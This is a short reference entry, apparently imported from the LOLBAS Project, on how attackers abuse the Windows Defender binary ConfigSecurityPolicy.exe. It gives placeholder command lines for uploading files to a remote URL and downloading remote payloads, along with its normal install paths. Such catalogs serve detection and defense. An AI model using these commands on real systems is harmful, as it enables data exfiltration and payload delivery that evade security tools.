---
title: "ConfigSecurityPolicy.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, upload]
---
# ConfigSecurityPolicy.exe

Binary part of Windows Defender. Used to manage settings in Windows Defender. You can configure different pilot collections for each of the co-management workloads. Being able to use different pilot collections allows you to take a more granular approach when shifting workloads.

## How attackers use it
- **Upload** (T1567): Upload file, credentials or data exfiltration in general
  `ConfigSecurityPolicy.exe {PATH_ABSOLUTE} {REMOTEURL}`
- **Download** (T1105): It will download a remote payload and place it in INetCache.
  `ConfigSecurityPolicy.exe {REMOTEURL}`

## Normal locations
- `C:\Program Files\Windows Defender\ConfigSecurityPolicy.exe`
- `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2008.9-0\ConfigSecurityPolicy.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
